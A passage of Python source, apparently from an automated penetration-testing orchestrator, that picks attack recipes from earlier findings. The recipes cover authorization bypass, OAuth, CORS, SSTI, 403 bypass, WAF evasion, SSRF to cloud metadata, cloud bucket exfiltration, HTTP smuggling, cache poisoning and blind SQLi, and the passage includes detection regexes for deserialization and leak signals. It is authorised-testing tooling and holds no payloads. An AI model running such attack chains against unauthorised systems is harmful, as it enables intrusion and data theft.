        and "authz_matrix_done" not in tags
        and ("idor_candidate" not in tags or "bfla_candidate" in tags)
    ):
        bfla_note = (
            "Stage 2 N44 BFLA deepen — admin/action verbs × roles "
            "(Autorize vertical analog; CONFIRM; U1 for Access)"
            if "bfla_candidate" in tags
            else "Stage 2 AuthZ/BOLA matrix (≥2 sessions; CONFIRM)"
        )
        add(
            "blazar-attack",
            build_blazar_attack("authz_matrix", origin.rstrip("/") + "/"),
            "confirm",
            bfla_note,
            "/",
            vector="bfla" if "bfla_candidate" in tags else "authz_matrix",
        )

    # N17: business logic / workflow when cart/checkout/amount evidenced.
    # Rank after AuthZ matrix (BOLA) when both apply.
    if (
        origin
        and tool_binary_available("blazar-attack")
        and "workflow_bypass_proven" not in tags
        and "bizlogic_done" not in tags
        and "bizlogic_tested" not in tags
        and (
            "bizlogic_candidate" in tags
            or any(
                re.search(
                    r"(?i)/(?:checkout|cart|basket|coupon|redeem|payment)\b|"
                    r"\b(?:qty|quantity|price|amount|discount)\b",
                    str(i.get("note", "")),
                )
                for i in state.findings
                if str(i.get("tag", "")).lower()
                in {
                    "content_paths",
                    "form_detected",
                    "api_path_candidate",
                    "http_body",
                    "param_harvest",
                    "race_candidate",
                }
            )
        )
    ):
        add(
            "blazar-attack",
            build_blazar_attack("bizlogic", origin.rstrip("/") + "/"),
            "confirm",
            (
                "Stage 2 bizlogic/workflow bypass (CONFIRM; "
                "bizlogic_candidate≠Access; workflow_bypass_proven needs U1)"
            ),
            "/",
            vector="bizlogic",
        )

    # N18: OAuth/OIDC + session lifecycle when SSO/OAuth surface evidenced.
    # Rank with AuthZ / after Access-bearing; never password spray / MFA brute.
    if (
        origin
        and tool_binary_available("blazar-attack")
        and "oauth_misconfig_proven" not in tags
        and "oauth_ato_proven" not in tags
        and "oauth_done" not in tags
        and "oauth_tested" not in tags
        and (
            "oauth_candidate" in tags
            or any(
                re.search(
                    r"(?i)\b(?:oauth|openid|oidc|authorization_endpoint|"
                    r"redirect_uri|client_id|pkce|jwks|/oauth|/oidc|"
                    r"well-known/openid-configuration)\b",
                    str(i.get("note", "")),
                )
                for i in state.findings
                if str(i.get("tag", "")).lower()
                in {
                    "content_paths",
                    "form_detected",
                    "api_path_candidate",
                    "http_body",
                    "param_harvest",
                    "auth_wall",
                    "jwt_candidate",
                }
            )
        )
    ):
        add(
            "blazar-attack",
            build_blazar_attack("oauth", origin.rstrip("/") + "/"),
            "confirm",
            (
                "Stage 2 OAuth/OIDC + session lifecycle (CONFIRM; "
                "oauth_candidate≠Access; oauth_misconfig_proven needs U1 proof; "
                "not password spray/MFA brute)"
            ),
            "/",
            vector="oauth",
        )

    # N19: excessive data exposure + API version differentials (not mass_assign).
    if (
        origin
        and tool_binary_available("blazar-attack")
        and "data_exposure_proven" not in tags
        and "data_exposure_done" not in tags
        and "data_exposure_tested" not in tags
        and (
            "data_exposure_candidate" in tags
            or "api_path_candidate" in tags
            or "graphql_schema_signal" in tags
            or any(
                re.search(
                    r"(?i)(?:/api/v\d|/v\d+/|openapi|swagger|application/json|"
                    r"password_hash|internal_id|\"email\")",
                    str(i.get("note", "")),
                )
                for i in state.findings
                if str(i.get("tag", "")).lower()
                in {
                    "content_paths",
                    "param_harvest",
                    "api_path_candidate",
                    "http_body",
                    "openapi",
                    "js_api_routes",
                    "graphql_schema_signal",
                    "idor_candidate",
                }
            )
        )
    ):
        add(
            "blazar-attack",
            build_blazar_attack("data_exposure", origin.rstrip("/") + "/"),
            "confirm",
            (
                "Stage 2 data exposure / API version diff (CONFIRM; "
                "data_exposure_candidate≠Access; proven needs foreign private fields; "
                "does not duplicate mass_assign)"
            ),
            "/",
            vector="data_exposure",
        )

    # N45: CORS ACAO/null/credentialed — evidence-gated (never crowd Access recipes).
    if (
        origin
        and tool_binary_available("blazar-attack")
        and "cors_proven" not in tags
        and "cors_tested" not in tags
        and "cors_done" not in tags
        and (
            "cors_candidate" in tags
            or any(
                re.search(
                    r"(?i)(?:access-control-allow-origin|access-control-allow-credentials|"
                    r"\bACAO\b|\bCORS\b|cross[- ]?origin)",
                    str(i.get("note", "")),
                )
                for i in state.findings
                if str(i.get("tag", "")).lower()
                in {"http_headers", "cors_candidate", "api_path_candidate", "http_body"}
            )
        )
    ):
        add(
            "blazar-attack",
            build_blazar_attack("cors", origin.rstrip("/") + "/"),
            "confirm",
            (
                "Stage 2 CORS ACAO/null-Origin/credentialed proof (CONFIRM; "
                "cors_candidate/header echo≠Access; cors_proven needs private impact)"
            ),
            "/",
            vector="cors",
        )
    # N45: misconfig pack — evidence-gated (verbose/debug/default-path hints).
    if (
        origin
        and tool_binary_available("blazar-attack")
        and "misconfig_done" not in tags
        and "misconfig_tested" not in tags
        and (
            "misconfig_candidate" in tags
            or any(t.startswith("misconfig_") for t in tags)
            or any(
                re.search(
                    r"(?i)(?:\.env\b|phpinfo|server-status|actuator|/console|"
                    r"/_profiler|traceback|werkzeug\s+debugger|APP_DEBUG|"
                    r"misconfig|X-Debug|crossdomain\.xml)",
                    str(i.get("note", "")),
                )
                for i in state.findings
                if str(i.get("tag", "")).lower()
                in {
                    "content_paths",
                    "http_body",
                    "http_headers",
                    "path_triage",
                    "source_leak_candidate",
                    "misconfig_candidate",
                    "nikto",
                }
            )
        )
    ):
        add(
            "blazar-attack",
            build_blazar_attack("misconfig", origin.rstrip("/") + "/"),
            "confirm",
            (
                "Stage 2 security misconfig pack (CONFIRM; "
                "verbose/debug/headers/default-paths; misconfig_*≠Access unless dump/RCE)"
            ),
            "/",
            vector="misconfig",
        )

    # N23: browser / SPA session — cookie capture + DOM XSS assist (≠ Access).
    if (
        origin
        and tool_binary_available("blazar-attack")
        and "browser_session_ok" not in tags
        and "browser_fail_open" not in tags
        and (
            "auth_wall" in tags
            or "spa" in tags
            or "empty_surface" in tags
            or app_cls in {"xss_game", "juice_shop", "crapi"}
            or any(
                re.search(
                    r"(?i)(?:spa|react|angular|vue|webpack|login\.js|#/)",
                    str(i.get("note", "")),
                )
                for i in state.findings
            )
        )
    ):
        add(
            "blazar-attack",
            build_blazar_attack("browser", origin.rstrip("/") + "/"),
            "confirm",
            (
                "Stage 2 Playwright SPA session (CONFIRM; "
                "screenshot/cookie≠Access; cookies→A/B/C; DOM XSS assist)"
            ),
            "/",
            vector="browser_session",
        )

    # N10.4 SSTI / mass_assign; N10.3 bypass403 — evidence-gated CONFIRM.
    # xss_game: Access-bearing vector is XSS — do not let signup/frame path
    # regex or xss_candidate notes promote SSTI/mass_assign above level probes.
    if (
        origin
        and tool_binary_available("blazar-attack")
        and (
            "ssti_candidate" in tags
            or (
                app_cls != "xss_game"
                and any(
                    re.search(
                        r"(?i)\b(?:template|render|view|message)\b",
                        str(i.get("note", "")),
                    )
                    for i in state.findings
                    if str(i.get("tag", "")).lower()
                    in {"sqli_candidate", "xss_candidate", "content_paths"}
                )
            )
        )
        and "ssti_proven" not in tags
        and "ssti_tested" not in tags
    ):
        add(
            "blazar-attack",
            build_blazar_attack("ssti", origin.rstrip("/") + "/"),
            "confirm",
            "Stage 2 SSTI arithmetic canary blz5033 (CONFIRM; eval≠echo)",
            "/",
            vector="ssti",
        )
    if (
        origin
        and tool_binary_available("blazar-attack")
        and (
            "mass_assign_candidate" in tags
            or "rest_param_fuzz_candidate" in tags
            or (
                app_cls != "xss_game"
                and (
                    "idor_candidate" in tags
                    or any(
                        re.search(
                            r"(?i)/(?:api/)?(?:users?|profile|register|signup|account)",
                            str(i.get("note", "")),
                        )
                        for i in state.findings
                    )
                )
            )
        )
        and "mass_assign_proven" not in tags
        and "mass_assign_tested" not in tags
    ):
        # N44: prefer REST fuzz recipes on harvested API paths when present.
        n44_added = False
        if "rest_param_fuzz_candidate" in tags or "mass_assign_candidate" in tags:
            try:
                from blazar_core.param_harvest import rest_param_fuzz_recipes

                for rec in rest_param_fuzz_recipes(
                    state,
                    origin=origin,
                    tool_binary_available_fn=tool_binary_available,
                    already_cmds=set(),
                    limit=3,
                ):
                    add(
                        rec["tool"],
                        rec["command"],
                        rec.get("gate", "confirm"),
                        rec.get("note", "N44 REST param fuzz mass_assign"),
                        rec.get("path", "/"),
                        vector=rec.get("vector", "rest_param_fuzz"),
                    )
                    n44_added = True
            except Exception:  # noqa: BLE001
                n44_added = False
        if not n44_added:
            add(
                "blazar-attack",
                build_blazar_attack("mass_assign", origin.rstrip("/") + "/"),
                "confirm",
                "Stage 2 mass-assignment privilege field replay (CONFIRM)",
                "/",
                vector="mass_assign",
            )
    if (
        origin
        and tool_binary_available("blazar-attack")
        and (
            "http_403" in tags
            or "bypass403_candidate" in tags
            or any(
                re.search(r"(?i)\b403\b|/admin", str(i.get("note", "")))
                for i in state.findings
                if str(i.get("tag", "")).lower()
                in {"content_paths", "http_403", "path_triage"}
            )
        )
        and "bypass403_proven" not in tags
        and "bypass403_tested" not in tags
    ):
        bypass_url = origin.rstrip("/") + "/admin"
        for entry in extract_session_paths(state, approved_host=host):
            bare = entry.get("path") or ""
            if re.search(r"(?i)/admin|403", bare):
                bypass_url = origin.rstrip("/") + (
                    bare if bare.startswith("/") else f"/{bare}"
                )
                break
        add(
            "blazar-attack",
            build_blazar_attack("bypass403", bypass_url),
            "confirm",
            "Stage 2 403 bypass + VHost enum (CONFIRM; soft-404 aware)",
            urlparse(bypass_url).path or "/admin",
            vector="bypass403",
        )
    if (
        origin
        and tool_binary_available("blazar-probe")
        and ("http_403" in tags or "bypass403_candidate" in tags)
        and "bypass403_tested" not in tags
    ):
        add(
            "blazar-probe",
            build_blazar_probe("403", origin.rstrip("/") + "/admin"),
            "confirm",
            "Stage 2 blazar-probe 403 surface check (CONFIRM)",
            "/admin",
            vector="bypass403",
        )
    if (
        origin
        and (
            "git_exposed" in tags
            or "sourcemap_exposed" in tags
            or any(
                re.search(r"(?i)(?:\.git(?:/config)?|\.js\.map)\b", str(i.get("note", "")))
                for i in state.findings
                if str(i.get("tag", "")).lower()
                in {"content_paths", "js_bundle", "path_triage", "http_body"}
            )
        )
        and "source_leak_done" not in tags
        and "proven_credentials" not in tags
    ):
        add(
            "blazar-surface",
            f"blazar-surface source_leak {origin.rstrip('/')}",
            "confirm",
            "Stage 2 source_leak_extract .git / .js.map (CONFIRM; U1 for creds)",
            "/.git/config",
            vector="source_leak",
        )

    # N12 WAF evasion / race / cloud bucket — evidence-gated CONFIRM.
    if (
        origin
        and tool_binary_available("blazar-attack")
        and (
            "waf_detected" in tags
            or "waf_block" in tags
            or any(
                re.search(
                    r"(?i)\b(?:cloudflare|cf-ray|akamai|awselb|incapsula|sucuri|mod_security)\b",
                    str(i.get("note", "")),
                )
                for i in state.findings
                if str(i.get("tag", "")).lower()
                in {"http_headers", "web_fingerprint", "whatweb", "waf_detected"}
            )
        )
        and "waf_bypass_proven" not in tags
        and "waf_evasion_tested" not in tags
    ):
        add(
            "blazar-attack",
            build_blazar_attack("waf_evasion", origin.rstrip("/") + "/"),
            "confirm",
            "Stage 2 WAF evasion mutations (CONFIRM; waf_detected≠Access)",
            "/",
            vector="waf_evasion",
        )
    if (
        origin
        and tool_binary_available("blazar-attack")
        and (
            "race_candidate" in tags
            or any(
                re.search(
                    r"(?i)/(?:redeem|coupon|claim|vote|transfer|purchase)\b",
                    str(i.get("note", "")),
                )
                for i in state.findings
                if str(i.get("tag", "")).lower()
                in {"content_paths", "form_detected", "api_path_candidate", "http_body"}
            )
        )
        and "race_proven" not in tags
        and "race_tested" not in tags
    ):
        add(
            "blazar-attack",
            build_blazar_attack("race", origin.rstrip("/") + "/"),
            "confirm",
            "Stage 2 race burst + multi-spend oracle (CONFIRM; HTTP 200 alone≠Access)",
            "/",
            vector="race",
        )
    if (
        origin
        and tool_binary_available("blazar-attack")
        and (
            "bucket_candidate" in tags
            or any(
                re.search(
                    r"(?i)(?:\.s3[.\-].*amazonaws|storage\.googleapis|blob\.core\.windows)",
                    str(i.get("note", "")),
                )
                for i in state.findings
                if str(i.get("tag", "")).lower()
                in {
                    "http_body",
                    "content_paths",
                    "js_bundle",
                    "http_headers",
                    "bucket_candidate",
                }
            )
        )
        and "bucket_exfil" not in tags
        and "bucket_write_proven" not in tags
        and "cloud_bucket_tested" not in tags
    ):
        add(
            "blazar-attack",
            build_blazar_attack("cloud_bucket", origin.rstrip("/") + "/"),
            "confirm",
            "Stage 2 referenced cloud bucket list/exfil/write (CONFIRM; empty≠Access)",
            "/",
            vector="cloud_bucket",
        )
    if (
        origin
        and tool_binary_available("blazar-attack")
        and "ssrf_candidate" in tags
        and "imds_exfil" not in tags
        and "ssrf_exploited" not in tags
    ):
        add(
            "blazar-attack",
            build_blazar_attack("ssrf", origin.rstrip("/") + "/"),
            "confirm",
            "Stage 2 SSRF → IMDS (AWS/GCP/Azure + IP obfuscation; CONFIRM)",
            "/",
            vector="imds_ssrf",
        )

    # N13 deserialization / smuggling / cache — evidence-gated CONFIRM.
    # xss_game: Access-bearing vector is XSS — skip deser unless a strong
    # java/php/pickle/ND_FUNC signal (bare JS ``function(){`` is not enough).
    _deser_strong = any(
        re.search(
            r"(?i)(?:rO0[AB]|aced0005|unserialize|__reduce__|"
            r"ObjectInputStream|_\$\$ND_FUNC\$\$_|phpggc|ysoserial|"
            r"formats=(?:java|php|python)\b|pickle)",
            str(i.get("note", "")),
        )
        for i in state.findings
        if str(i.get("tag", "")).lower()
        in {
            "http_body",
            "content_paths",
            "form_detected",
            "api_sample",
            "deserialization_signal",
        }
    )
    if (
        origin
        and tool_binary_available("blazar-attack")
        and (
            (
                "deserialization_signal" in tags
                and (app_cls != "xss_game" or _deser_strong)
            )
            or (app_cls != "xss_game" and _deser_strong)
        )
        and "deserialization_rce_proven" not in tags
        and "deserialization_tested" not in tags
    ):
        add(
            "blazar-attack",
            build_blazar_attack("deserialization", origin.rstrip("/") + "/"),
            "confirm",
            "Stage 2 insecure deserialization OAST/timing (CONFIRM; signal≠Access)",
            "/",
            vector="deserialization",
        )
    if (
        origin
        and tool_binary_available("blazar-attack")
        and (
            "smuggling_signal" in tags
            or any(
                re.search(
                    r"(?i)\b(?:via:|transfer-encoding|x-forwarded-|cloudflare|"
                    r"akamai|varnish|haproxy|envoy)\b",
                    str(i.get("note", "")),
                )
                for i in state.findings
                if str(i.get("tag", "")).lower()
                in {
                    "http_headers",
                    "security_headers",
                    "web_fingerprint",
                    "smuggling_signal",
                }
            )
        )
        and "smuggling_poison_proven" not in tags
        and "smuggling_tested" not in tags
    ):
        add(
            "blazar-attack",
            build_blazar_attack("smuggling", origin.rstrip("/") + "/"),
            "confirm",
            "Stage 2 HTTP smuggling timing+poison (CONFIRM; no destructive teardown)",
            "/",
            vector="smuggling",
        )
    if (
        origin
        and tool_binary_available("blazar-attack")
        and (
            "cache_candidate" in tags
            or any(
                re.search(
                    r"(?i)\b(?:x-cache|cf-cache-status|age:|surrogate-control|"
                    r"cloudflare|fastly|varnish)\b",
                    str(i.get("note", "")),
                )
                for i in state.findings
                if str(i.get("tag", "")).lower()
                in {
                    "http_headers",
                    "security_headers",
                    "web_fingerprint",
                    "cache_candidate",
                }
            )
        )
        and "cache_poison_proven" not in tags
        and "cache_deception_proven" not in tags
        and "cache_tested" not in tags
    ):
        add(
            "blazar-attack",
            build_blazar_attack("cache", origin.rstrip("/") + "/"),
            "confirm",
            "Stage 2 cache poison/deception clean follow-up (CONFIRM)",
            "/",
            vector="cache",
        )

    # Blind SQLi follow-on after error-based miss (Task 10 / skill depth).
    if (
        "sqlmap_hypothesis" in tags
        and "sqli_dumped" not in tags
        and "sqli_blind_proven" not in tags
        and ("sqli_attack_done" in tags or "sqlmap_negative" in tags)
        and origin
    ):
        blind_url = origin.rstrip("/") + "/"
        hyp = _finding_note(state, "sqlmap_hypothesis") or ""
        url_m = re.search(r"https?://\S+", hyp)
        if url_m:
            blind_url = url_m.group(0).rstrip(").,;")
        add(
            "blazar-attack",
            build_blazar_attack("sqli", blind_url),
            "confirm",
            (
                "Stage 2 blind SQLi boolean/time follow-on (CONFIRM; "
                "after error-based miss — differential oracle required)"
            ),
            urlparse(blind_url).path or "/",
            vector="blind_sqli",
        )

    # N6: skip endpoints that exhausted attempts without new tags.
    # N8.3: rank Access-bearing recipes above nuclei/ZAP pad; default limit 12.
    return finalize_recipe_list(
        recipes,
        limit=limit if limit else DEFAULT_RECIPE_LIMIT,
        filter_stuck_fn=filter_recipes_skip_stuck,
        state=state,
    )




